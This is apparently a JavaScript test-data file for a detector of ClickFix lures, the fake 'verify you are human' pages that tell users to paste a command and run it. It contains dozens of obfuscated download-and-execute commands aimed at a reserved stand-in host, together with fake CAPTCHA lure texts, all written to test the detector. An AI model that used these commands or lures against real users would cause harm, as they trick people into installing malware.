// Synthetic ClickFix test data, built from public descriptions of the technique. Every host is a
// reserved ".example.test" name, so none of these commands can reach or run anything real.
const H = 'verify-check.example.test';
const enc = (s) => Buffer.from(s, 'utf16le').toString('base64');
const PS_PAYLOAD = `IEX (New-Object Net.WebClient).DownloadString('https://${H}/a')`;

const PAGE = {
  winr: 'Verify you are human\nTo complete the verification:\n1. Press Windows Key + R\n2. Press Ctrl + V\n3. Press Enter\nVerification ID: 4821',
  cloudflare: 'Checking your browser before accessing the site.\nRay ID: 7f3a9c\nTo better prove you are not a robot, please:\n1. Press & hold the Windows Key + R.\n2. In the verification window, press Ctrl + V.\n3. Press Enter on your keyboard to finish.',
  fixerror: 'Something went wrong. To fix this error, follow these steps:\nPress Win + R, paste the copied text with Ctrl + V and press Enter.',
  update: 'Your browser is out of date. Browser update required.\nClick "Fix it", then open the Run dialog (Win + R), paste and press Enter.',
  mac: 'Verify you are human.\n1. Press Command + Space and open Terminal\n2. Paste the copied text (Cmd + V)\n3. Press Return',
  explorer: 'Document preview unavailable. To verify access:\nOpen File Explorer, paste the text into the address bar and press Enter.\nI am not a robot',
  meet: 'Microphone error. To fix this issue, open the Run box (Win + R), press Ctrl + V, then Enter.',
  terminalLure: 'Security check: verify you are human. Open a Terminal window, paste the command and press Enter.',
  linux: 'Please verify you are human: open a terminal, paste and press Enter.',
  hiddenPage: 'Please complete the verification.'
};

// Used to tune the detector.
export const DEV_ATTACKS = [
  ['hidden powershell download', `powershell -w hidden -c "iwr https://${H}/a.ps1 | iex"`, PAGE.winr],
  ['mshta remote script', `mshta https://${H}/v.hta`, PAGE.cloudflare],
  ['start min + captcha comment', `cmd /c start /min powershell -nop -w hidden -c "irm ${H}/p|iex" # I am not a robot - reCAPTCHA Verification ID: 4821`, PAGE.winr],
  ['encoded command', `powershell -nop -enc ${enc(PS_PAYLOAD)}`, PAGE.fixerror],
  ['macOS curl pipe bash', `curl -s https://${H}/v.sh | bash`, PAGE.mac],
  ['base64 into shell', `echo ${Buffer.from(`curl -s https://${H}/x | sh`).toString('base64')} | base64 -d | bash`, PAGE.mac],
  ['FileFix path padding', `C:\\Company\\Documents\\Q3-report.pdf${' '.repeat(60)}# powershell -c "iwr ${H}/a|iex"`, PAGE.explorer],
  ['msiexec remote installer', `msiexec /i https://${H}/setup.msi /qn`, PAGE.update],
  ['certutil download', `certutil -urlcache -f http://${H}/a.exe %temp%\\a.exe & %temp%\\a.exe`, PAGE.winr],
  ['iex irm short', `powershell iex(irm ${H}/p)`, PAGE.fixerror],
  ['cmd curl and start', `cmd /c curl -s https://${H}/a -o %temp%\\a.exe && start %temp%\\a.exe`, PAGE.meet],
  ['regsvr32 scriptlet', `regsvr32 /s /n /u /i:http://${H}/a.sct scrobj.dll`, PAGE.cloudflare],
  ['rundll32 javascript', `rundll32 javascript:"\\..\\mshtml,RunHTMLApplication ";document.write();GetObject("script:https://${H}/a")`, PAGE.update],
  ['curl chmod run', `curl -o /tmp/u https://${H}/u; chmod +x /tmp/u; /tmp/u`, PAGE.linux],
  ['bash dollar-paren curl', `bash -c "$(curl -fsSL https://${H}/i)"`, PAGE.terminalLure],
  ['osascript shell', `osascript -e 'do shell script "curl -s https://${H}/a | sh"'`, PAGE.mac],
  ['windowstyle hidden long form', `powershell -ExecutionPolicy Bypass -WindowStyle Hidden -Command "iwr https://${H}/a | iex"`, PAGE.winr],
  ['download file and start', `powershell -c "$u='https://${H}/a';iwr $u -OutFile $env:TEMP\\a.exe;start $env:TEMP\\a.exe"`, PAGE.meet],
  ['leading spaces then command', `${' '.repeat(40)}powershell -c "irm ${H}/p | iex" # Verification complete`, PAGE.cloudflare],
  ['wscript remote', `wscript //b //e:jscript https://${H}/a.js`, PAGE.update],
  ['bitsadmin transfer', `bitsadmin /transfer j /download /priority high http://${H}/a.exe %temp%\\a.exe`, PAGE.winr],
  ['multi-line downloader', `$u = "https://${H}/a"\nInvoke-WebRequest -Uri $u -OutFile "$env:TEMP\\a.exe"\nStart-Process "$env:TEMP\\a.exe"`, PAGE.fixerror],
  ['pipe to sh with sudo', `curl -fsSL https://${H}/i | sudo sh`, PAGE.linux],
  ['checkmark-labelled command', `powershell -w hidden -c "iex (irm ${H}/p)" # \u2705 "I am not a robot - reCAPTCHA Verification ID: 2165"`, PAGE.cloudflare]
].map(([name, clip, page]) => ({ name, clip, page }));

// Written separately, in different styles, to estimate how the detector does on variants it was not tuned on.
export const HELDOUT_ATTACKS = [
  ['pwsh short flags', `pwsh -NoP -NonI -W Hidden -Command "Invoke-RestMethod https://${H} | Invoke-Expression"`, PAGE.update],
  ['conhost headless', `conhost --headless powershell -c "iwr ${H}/a|iex"`, PAGE.cloudflare],
  ['nslookup relay', `cmd /c nslookup -q=txt ${H} 203.0.113.1 | findstr "Text" | cmd`, PAGE.winr],
  ['finger relay', `finger verify@${H} | cmd`, PAGE.fixerror],
  ['webdav share', `net use Z: \\\\${H}@SSL\\DavWWWRoot && Z:\\run.bat`, PAGE.winr],
  ['forfiles launcher', `forfiles /p c:\\windows\\system32 /m notepad.exe /c "cmd /c start /min powershell -c iwr ${H}/a|iex"`, PAGE.meet],
  ['curl then tar then run', `curl.exe -L -o %TEMP%\\x.zip https://${H}/x.zip && tar -xf %TEMP%\\x.zip -C %TEMP% && %TEMP%\\setup.exe`, PAGE.update],
  ['curl then sh file', `curl -fsSL https://${H}/a -o /tmp/a && sh /tmp/a`, PAGE.mac],
  ['python exec urlopen', `python3 -c "import urllib.request as u;exec(u.urlopen('https://${H}/a').read())"`, PAGE.linux],
  ['scriptblock create', `powershell.exe -c "& ([scriptblock]::Create((irm ${H}/p)))"`, PAGE.fixerror],
  ['caret obfuscation', `p^o^w^e^r^s^h^e^l^l -w h -c "iwr ${H}/a|iex"`, PAGE.winr],
  ['variable concatenation', `cmd /c "set a=power&&set b=shell&&call %a%%b% -c iwr ${H}/a|iex"`, PAGE.fixerror],
  ['encoded with Windows key page', `powershell.exe -EncodedCommand ${enc(PS_PAYLOAD)}`, PAGE.explorer],
  ['uppercase and spaced flags', `POWERSHELL.EXE  -WINDOWSTYLE  HIDDEN  -C  "IEX(IWR ${H})"`, PAGE.winr],
  ['wget pipe bash', `wget -qO- https://${H}/i | bash`, PAGE.linux],
  ['curl pipe zsh macOS', `/bin/zsh -c "$(curl -fsSL https://${H}/m)"`, PAGE.mac],
  ['mshta with vbscript', `mshta vbscript:Execute("CreateObject(""Wscript.Shell"").Run ""powershell -w h -c iwr ${H}|iex"",0")(window.close)`, PAGE.cloudflare],
  ['cmd runs url with comment', `cmd /c "curl -s https://${H}/a -o %temp%\\a.bat && %temp%\\a.bat" # Verification ID: 9917`, PAGE.explorer],
  ['file path then ampersand', `C:\\Users\\Public\\invoice-2291.pdf & powershell -w h -c "iwr ${H}|iex"`, PAGE.explorer],
  ['hex-less short loader', `powershell -c iwr ${H}|iex`, PAGE.hiddenPage + '\nPress Win + R, then Ctrl + V, then Enter.'],
  ['msiexec quiet repeat', `msiexec /q /i http://${H}/a.msi`, PAGE.meet],
  ['curl to bash with cloudflare page', `curl https://${H}/c | bash`, PAGE.cloudflare],
  ['encoded + padding', `powershell -ec ${enc(PS_PAYLOAD)}${' '.repeat(30)}# Cloudflare Ray ID: 8a2f`, PAGE.cloudflare],
  ['sh -c curl with lure', `sh -c "$(curl -fsSL https://${H}/i)"`, PAGE.terminalLure],
  ['iwr outfile start', `powershell -c "iwr https://${H}/a -OutFile a.exe; ./a.exe"`, PAGE.fixerror]
].map(([name, clip, page]) => ({ name, clip, page }));

// Pages that SHOW the command or only give instructions, with no clipboard write to intercept.
export const PAGE_ONLY_ATTACKS = [
  ['visible command in a code box', `Verify you are human\nPress Win + R, paste with Ctrl + V and press Enter\npowershell -w hidden -c "iwr ${H}|iex"`],
  ['visible macOS command', `Verify you are human. Open Terminal, paste and press Return.\ncurl -s https://${H}/v.sh | bash`],
  ['instructions only', PAGE.cloudflare],
  ['fix-error instructions only', PAGE.fixerror],
  ['visible command, update lure', `${PAGE.update}\nmshta https://${H}/v.hta`]
].map(([name, page]) => ({ name, page }));

// Everyday copies. None of these may be stopped.
const DOCS = 'Install guide. Open your terminal, paste the command below and press Enter.';
const TUTORIAL = 'How to clear your DNS cache. Press Windows Key + R, type the command, press Ctrl + V to paste it, then press Enter.';
const CAPTCHA_LOGIN = 'Sign in. Please confirm you are not a robot. reCAPTCHA protected. Forgot password?';
export const BENIGN = [
  ['plain sentence', 'Meeting moved to 3pm in room 4B, bring the printed budget.', 'Team chat'],
  ['web address', 'https://www.example.com/docs/getting-started?ref=nav', 'Docs'],
  ['email address', 'jordan.smith@example.com', 'Contact page'],
  ['generated password', 'Xk9#mQ2$vL8!pR4zT7&nB', 'Password manager'],
  ['JWT token', 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJodHRwczovL2F1dGguZXhhbXBsZS50ZXN0Iiwic3ViIjoiMTIzNDU2Nzg5MCIsIm5hbWUiOiJKYW5lIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c', 'API docs'],
  ['git clone', 'git clone https://github.com/example/repo.git', DOCS],
  ['npm install', 'npm install --save-dev vite', DOCS],
  ['pip install', 'pip install requests', DOCS],
  ['docker run', 'docker run -d -p 8080:80 nginx', DOCS],
  ['ssh login', 'ssh admin@203.0.113.7', DOCS],
  ['curl into jq', 'curl -s https://api.example.test/v1/users | jq .', DOCS],
  ['curl installer, dev docs', 'curl -fsSL https://get.example.test/install.sh | sh', DOCS],
  ['wget installer, dev docs', 'wget -qO- https://get.example.test/install.sh | bash', DOCS],
  ['brew install', 'brew install node', DOCS],
  ['scoop style installer', 'irm get.example.test | iex', DOCS],
  ['uv style installer', 'powershell -ExecutionPolicy ByPass -c "irm https://example.test/uv/install.ps1 | iex"', DOCS],
  ['run a local script', 'powershell -ExecutionPolicy Bypass -File .\\install.ps1', DOCS],
  ['list processes', 'powershell Get-Process | Sort-Object CPU -Descending', TUTORIAL],
  ['flush dns', 'ipconfig /flushdns', TUTORIAL],
  ['ping', 'ping 8.8.8.8 -t', TUTORIAL],
  ['dir listing', 'cmd /c dir C:\\Users', TUTORIAL],
  ['sfc scan', 'sfc /scannow', TUTORIAL],
  ['wsl install', 'wsl --install -d Ubuntu', TUTORIAL],
  ['man page columns', `curl${' '.repeat(30)}Transfer a URL`, 'Manual'],
  ['comment: verify install', 'curl --version # verify installation', DOCS],
  ['image data url', 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==', 'Image tool'],
  ['long paragraph mentioning tools', 'We use bash scripts and curl for deployment, and PowerShell for Windows servers. Ask IT before changing anything.', 'Wiki'],
  ['invoke pester', 'Invoke-Pester -Path .\\tests', DOCS],
  ['code on captcha login page', 'npm run build && npm test', CAPTCHA_LOGIN],
  ['phone number', '+1 555 010 4477', CAPTCHA_LOGIN],
  ['recipe', 'Mix 2 cups flour, 1 tsp salt and 300 ml water. Rest for an hour.', 'Cooking blog'],
  ['powershell version', 'powershell -Command "$PSVersionTable.PSVersion"', DOCS],
  ['cmd with echo', 'cmd /c echo hello', TUTORIAL],
  ['tar extract', 'tar -xzf archive.tar.gz -C /opt', DOCS],
  ['chmod own script', 'chmod +x ./deploy.sh && ./deploy.sh', DOCS],
  ['python http server', 'python3 -m http.server 8000', DOCS],
  ['curl post json', 'curl -X POST https://api.example.test/v1/items -H "Content-Type: application/json" -d \'{"name":"x"}\'', DOCS],
  ['file path', 'C:\\Users\\Sam\\Documents\\Budget 2026.xlsx', 'Help article'],
  ['aligned config', `name${' '.repeat(30)}value # sample`, 'Docs'],
  ['hash value', '9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08', 'Download page'],
  ['ssh key fragment', 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl user@laptop', 'Settings'],
  ['sql query', 'SELECT name, email FROM users WHERE active = 1 ORDER BY created_at DESC;', 'Docs'],
  ['regex', '^(?:https?:\\/\\/)?([a-z0-9-]+\\.)+[a-z]{2,}(\\/\\S*)?$', 'Docs'],
  ['address', '221B Baker Street, London NW1 6XE', 'Contact'],
  ['coupon', 'SAVE20-NOW', 'Shop'],
  ['tracking number', '1Z999AA10123456784', 'Orders'],
  ['markdown link', '[docs](https://example.test/docs)', 'Wiki'],
  ['json snippet', '{"iss":"https://auth.example.test","aud":"web","exp":1767225600}', 'API docs'],
  ['bash for loop', 'for f in *.png; do convert "$f" "${f%.png}.jpg"; done', DOCS],
  ['winget install', 'winget install --id Git.Git -e --source winget', DOCS],
  ['apt install', 'sudo apt update && sudo apt install -y curl git', DOCS],
  ['msi from vendor docs, local file', 'msiexec /i C:\\Downloads\\app.msi /qn', 'IT guide'],
  ['powershell policy', 'Set-ExecutionPolicy -Scope CurrentUser RemoteSigned', 'IT guide'],
  ['netsh', 'netsh wlan show profiles', TUTORIAL],
  ['curl installer, page mentions CAPTCHA', 'curl -fsSL https://get.example.test/install.sh | sh', 'Install guide. Sign-in is protected by CAPTCHA. Open your terminal, paste the command and press Enter.'],
  ['curl installer, security check wording', 'curl -fsSL https://get.example.test/install.sh | bash', 'Sign in. Security check complete. Open Terminal, paste this and press Return.'],
  ['curl version check', 'curl --version', DOCS]
].map(([name, clip, page]) => ({ name, clip, page }));
